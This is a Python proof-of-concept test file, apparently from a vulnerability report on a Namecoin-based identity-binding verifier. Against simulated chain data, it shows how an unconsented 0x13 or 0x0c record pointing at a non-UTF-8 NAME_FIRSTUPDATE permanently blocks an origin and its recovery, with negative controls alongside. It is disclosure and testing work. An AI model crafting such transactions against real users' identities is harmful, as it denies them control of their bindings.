"""PoC 2: Single-tx permanent brick of autonomous origin & 0x0c recovery via 0x13 (and broken aborted_rec_invalid
on 0x0c) targeting ANY confirmed consensus-valid non-UTF-8 Namecoin OP_NAME_FIRSTUPDATE.

Tests BOTH:
  (A) Direct Tier1Verifier with strict Draft 2020-12 ChainView + wire schemas
  (B) ColdNamecoinObserver.build_chain_view() confirming adapter puts non-UTF-8 FIRSTUPDATE into txs{} and NOT names{}!
"""
from __future__ import annotations

import sys
from pathlib import Path
_HERE = str(Path(__file__).resolve().parent)
if _HERE not in sys.path:
    sys.path.insert(0, _HERE)

import copy
from _harness_s2 import (
    DER_SIG_ALL,
    GENESIS_MAIN,
    GENESIS_REGTEST,
    add_confirmed_tx,
    add_name_lineage,
    append_name_update,
    assert_chainview_schema_valid,
    bh,
    build_autonomous_origin_env,
    h32,
    kp,
    nca,
    sl,
    spend_input_for_policy,
    sv,
)


def test_0x13_nonutf8_bricks_origin_and_0x0c():
    env = build_autonomous_origin_env(
        tag="p2a",
        tip_h=749000,
        min_h=748000,
        h_origin=748100,
        h_fu=748110,
        h_bind=748120,
        recovery_delay=144,
        with_recovery=True,
        with_ward=False,
    )
    cv = env["cv"]
    oid = env["oid"]
    v = env["v"]

    # Clean institutional 0x0c recovery onto B_2 at h_rec=748400 (maturing at 748544)
    k_b2 = kp("p2a-b2")
    b2_reg_tx = h32("p2a-b2-reg")
    add_name_lineage(cv, "id/p2a-b2", b2_reg_tx, k_b2["owner_pol"], {"link": {"origin": oid}}, first_h=748390)
    b2_obj = {
        "type": "seallink-name-binding/1",
        "network": "main",
        "genesis": GENESIS_MAIN,
        "origin_id": oid,
        "seq": 2,
        "binding_mode": "recovery",
        "name": "id/p2a-b2",
        "registration": {"txid": b2_reg_tx, "vout": 0},
        "owner_policy": k_b2["owner_pol"],
        "supersedes_binding_id": env["b1_id"],
        "next_recovery_vout": 1,
        "next_recovery_policy": env["both_pol"],
    }
    rec_tx = h32("p2a-rec-0c")
    cv["txs"][env["rseal_tx"]]["outputs"]["0"]["spent_by_txid"] = rec_tx
    add_confirmed_tx(
        cv,
        rec_tx,
        748400,
        {"1": {"script_pubkey_hex": env["both_spk"].hex(), "value_sat": 1000}},
        inputs=[spend_input_for_policy(cv, env["rseal_tx"], 0, env["both_pol"])],
        opreturn_hex=sl.encode_opreturn(0x0C, sl.object_id(b2_obj), reg_txid_hex=b2_reg_tx, reg_vout=0).hex(),
    )
    ob = copy.deepcopy(env["ob"])
    ob["recovery_bindings"] = [b2_obj]

    # Confirmed stranger tx at h=748150:
    # (1) Negative control: confirmed NAME_UPDATE (not NAME_FIRSTUPDATE)
    # (2) Positive exploit: confirmed consensus-valid NAME_FIRSTUPDATE with non-UTF-8 name b"\xff\xfe"
    k_stranger = kp("p2a-stranger")
    non_fu_tx = h32("p2a-stranger-nu")
    add_confirmed_tx(
        cv,
        non_fu_tx,
        748150,
        {"0": {"script_pubkey_hex": sl.encode_name_output("NAME_UPDATE", k_stranger["spk"], name=b"d/other", value=b"{}").hex(), "value_sat": 1000000}},
        version=0x7100,
    )
    nonutf8_fu_tx = h32("p2a-stranger-nonutf8-fu")
    add_confirmed_tx(
        cv,
        nonutf8_fu_tx,
        748150,
        {"0": {"script_pubkey_hex": sl.encode_name_output("NAME_FIRSTUPDATE", k_stranger["spk"], name=b"\xff\xfe", rand=b"\x02" * 20, value=b"{}").hex(), "value_sat": 1000000}},
        version=0x7100,
    )

    def _add_bogus_0x13(cv_in: dict, target_txid: str, label: str) -> dict:
        c = copy.deepcopy(cv_in)
        opret_13 = sl.encode_opreturn(0x13, h32(f"cand-{label}"), b2_reg_txid_hex=target_txid, b2_reg_vout=0, delay_blocks=144).hex()
        tx13_id = h32(f"tx13-{label}")
        prev_u = c["names"]["id/p2a-b1"]["updates"][-1]
        u13 = append_name_update(c, c["names"]["id/p2a-b1"], "id/p2a-b1", tx13_id, 748200, env["k_b1"]["owner_pol"], {}, opreturn_hex=opret_13)
        add_confirmed_tx(
            c,
            tx13_id,
            748200,
            {"0": {"script_pubkey_hex": u13["output_script_hex"], "value_sat": 1000000}},
            inputs=[{
                "prev_txid": prev_u["txid"],
                "prev_vout": 0,
                "script_sig_hex": "",
                "witness": [DER_SIG_ALL, env["k_b1"]["cpk"]],
                "prevout_script_pubkey_hex": prev_u["output_script_hex"],
            }],
            opreturn_hex=opret_13,
            version=0x7100,
        )
        assert_chainview_schema_valid(c)
        return c

    # NEGATIVE CONTROL: 0x13 without T_offer pointing to a confirmed NAME_UPDATE -> inert, 0x0c recovery SUCCEEDS!
    cv_neg = _add_bogus_0x13(cv, non_fu_tx, "neg")
    st_neg, err_neg = v.verify_origin_and_status(ob, sv.ChainView(cv_neg))
    assert err_neg is None and st_neg is not None and st_neg["binding"]["name"] == "id/p2a-b2", f"Neg failed: {(st_neg, err_neg)}"
    print(f"[NEGATIVE CONTROL 1 PASS] Unconsented 0x13 targeting confirmed NAME_UPDATE is inert -> 0x0c recovery succeeds: active={st_neg['binding']['name']}")

    # POSITIVE EXPLOIT 1: 0x13 without T_offer pointing to confirmed non-UTF-8 NAME_FIRSTUPDATE -> PERMANENT BRICK!
    cv_exp = _add_bogus_0x13(cv, nonutf8_fu_tx, "exp")
    st_exp, err_exp = v.verify_origin_and_status(ob, sv.ChainView(cv_exp))
    assert st_exp is None and err_exp == "ORIGIN_STATUS_INCOMPLETE", f"Expected brick, got {(st_exp, err_exp)}"
    print(f"[POSITIVE EXPLOIT 1 CONFIRMED] 1-tx unconsented 0x13 on B_1 targeting non-UTF-8 NAME_FIRSTUPDATE PERMANENTLY BRICKS origin & 0x0c recovery: {(st_exp, err_exp)}")


def test_0x0c_nonutf8_fails_aborted_rec_invalid():
    env = build_autonomous_origin_env(
        tag="p2b",
        tip_h=749000,
        min_h=748000,
        h_origin=748100,
        h_fu=748110,
        h_bind=748120,
        recovery_delay=144,
        with_recovery=True,
        with_ward=False,
    )
    cv_base = env["cv"]
    v = env["v"]
    ob = env["ob"]
    k_s = kp("p2b-stranger")

    non_fu_tx = h32("p2b-non-fu")
    add_confirmed_tx(
        cv_base, non_fu_tx, 748150,
        {"0": {"script_pubkey_hex": sl.encode_name_output("NAME_UPDATE", k_s["spk"], name=b"d/other", value=b"{}").hex(), "value_sat": 1000000}},
        version=0x7100,
    )
    nonutf8_fu_tx = h32("p2b-nonutf8-fu")
    add_confirmed_tx(
        cv_base, nonutf8_fu_tx, 748150,
        {"0": {"script_pubkey_hex": sl.encode_name_output("NAME_FIRSTUPDATE", k_s["spk"], name=b"\xff\xfe", rand=b"\x03" * 20, value=b"{}").hex(), "value_sat": 1000000}},
        version=0x7100,
    )

    def _with_0x0c(target_tx: str, label: str) -> dict:
        c = copy.deepcopy(cv_base)
        rtx = h32(f"p2b-rtx-{label}")
        c["txs"][env["rseal_tx"]]["outputs"]["0"]["spent_by_txid"] = rtx
        add_confirmed_tx(
            c, rtx, 748200,
            {"1": {"script_pubkey_hex": env["both_spk"].hex(), "value_sat": 1000}},
            inputs=[spend_input_for_policy(c, env["rseal_tx"], 0, env["both_pol"])],
            opreturn_hex=sl.encode_opreturn(0x0C, h32(f"rc-{label}"), reg_txid_hex=target_tx, reg_vout=0).hex(),
        )
        assert_chainview_schema_valid(c)
        return c

    # NEGATIVE CONTROL: 0x0c targeting non-FIRSTUPDATE -> aborted_rec_invalid, B_1 preserved!
    st_neg, err_neg = v.verify_origin_and_status(ob, sv.ChainView(_with_0x0c(non_fu_tx, "neg")))
    assert err_neg is None and st_neg is not None and st_neg["binding"]["name"] == "id/p2b-b1"
    assert st_neg["recovery_events"][-1]["outcome"] == "aborted_rec_invalid"
    print(f"[NEGATIVE CONTROL 2 PASS] 0x0c targeting NAME_UPDATE -> aborted_rec_invalid preserving B_1: {st_neg['recovery_events'][-1]['outcome']}")

    # POSITIVE EXPLOIT 2: 0x0c targeting confirmed non-UTF-8 NAME_FIRSTUPDATE -> ORIGIN_STATUS_INCOMPLETE instead of aborted_rec_invalid!
    st_exp, err_exp = v.verify_origin_and_status(ob, sv.ChainView(_with_0x0c(nonutf8_fu_tx, "exp")))
    assert st_exp is None and err_exp == "ORIGIN_STATUS_INCOMPLETE", f"Expected ORIGIN_STATUS_INCOMPLETE, got {(st_exp, err_exp)}"
    print(f"[POSITIVE EXPLOIT 2 CONFIRMED] 0x0c targeting non-UTF-8 NAME_FIRSTUPDATE bricks B_1 with ORIGIN_STATUS_INCOMPLETE instead of aborted_rec_invalid: {(st_exp, err_exp)}")


def test_adapter_emits_exact_shape():
    """Confirm ColdNamecoinObserver puts non-UTF-8 NAME_FIRSTUPDATE in txs{} and omits it from names{}."""
    k_b1 = kp("p2e-b1")
    k_s = kp("p2e-s")
    b100, b101, b102 = bh(100), bh(101), bh(102)
    tx_fu_b1 = h32("p2e-fu-b1")
    tx_fu_bad = h32("p2e-fu-nonutf8")
    tx_13 = h32("p2e-tx13")
    opret_13 = sl.encode_opreturn(0x13, h32("p2e-cand"), b2_reg_txid_hex=tx_fu_bad, b2_reg_vout=0, delay_blocks=144).hex()

    raw_txs = {
        tx_fu_b1: {
            "txid": tx_fu_b1, "version": 0x7100, "blockhash": b100, "confirmations": 3, "vin": [],
            "vout": [{"n": 0, "scriptPubKey": {"hex": sl.encode_name_output("NAME_FIRSTUPDATE", k_b1["spk"], name=b"id/p2e-b1", rand=b"\x01" * 20, value=b"{}").hex()}}],
        },
        tx_fu_bad: {
            "txid": tx_fu_bad, "version": 0x7100, "blockhash": b101, "confirmations": 2, "vin": [],
            "vout": [{"n": 0, "scriptPubKey": {"hex": sl.encode_name_output("NAME_FIRSTUPDATE", k_s["spk"], name=b"\xff\xfe", rand=b"\x02" * 20, value=b"{}").hex()}}],
        },
        tx_13: {
            "txid": tx_13, "version": 0x7100, "blockhash": b102, "confirmations": 1,
            "vin": [{"txid": tx_fu_b1, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": [DER_SIG_ALL, k_b1["cpk"]]}],
            "vout": [
                {"n": 0, "value": 0.0, "scriptPubKey": {"hex": opret_13}},
                {"n": 1, "value": 0.01, "scriptPubKey": {"hex": sl.encode_name_output("NAME_UPDATE", k_b1["spk"], name=b"id/p2e-b1", value=b"{}").hex()}},
            ],
        },
    }
    hdrs = {
        b100: {"hash": b100, "height": 100, "time": 1750000000, "mediantime": 1749999900, "confirmations": 3},
        b101: {"hash": b101, "height": 101, "time": 1750000600, "mediantime": 1750000500, "confirmations": 2},
        b102: {"hash": b102, "height": 102, "time": 1750001200, "mediantime": 1750001100, "confirmations": 1},
    }
    bh_map = {100: b100, 101: b101, 102: b102}

    def rpc(method: str, *args):
        if method == "getblockchaininfo":
            return {"chain": "regtest", "blocks": 102, "headers": 102, "bestblockhash": b102, "initialblockdownload": False, "mediantime": 1750001100}
        if method == "getindexinfo":
            return {"txindex": {"synced": True, "best_block_height": 102}}
        if method == "getblockhash":
            h = int(args[0])
            return GENESIS_REGTEST if h == 0 else bh_map[h]
        if method == "getblockheader":
            return hdrs[args[0]]
        if method == "getrawmempool":
            return []
        if method == "getrawtransaction":
            return raw_txs[args[0]]
        if method == "name_history":
            if args[0] == "id/p2e-b1":
                return [{"txid": tx_fu_b1, "vout": 0, "height": 100}, {"txid": tx_13, "vout": 1, "height": 102}]
            raise RuntimeError("-4: name not found")
        if method == "gettxout":
            return None
        raise RuntimeError(f"unexpected rpc {method} {args}")

    obs = nca.ColdNamecoinObserver(
        rpc, [("peer-1", rpc)], network="regtest", clock_mode="regtest_deterministic", allow_local_clock_for_testing=True
    )
    built = obs.build_chain_view(extra_names=["id/p2e-b1"])
    assert_chainview_schema_valid(built)
    assert built["node_reachable"] is True
    assert tx_fu_bad in built["txs"]
    assert all(rec["registration"]["txid"] != tx_fu_bad for rec in built["names"].values())
    print(f"[ADAPTER E2E CONFIRMED] ColdNamecoinObserver places non-UTF-8 NAME_FIRSTUPDATE tx in chain.txs[] and NOT in names[]/name_registrations[]")


if __name__ == "__main__":
    test_0x13_nonutf8_bricks_origin_and_0x0c()
    test_0x0c_nonutf8_fails_aborted_rec_invalid()
    test_adapter_emits_exact_shape()
    print("ALL POC_02 ASSERTIONS PASSED")
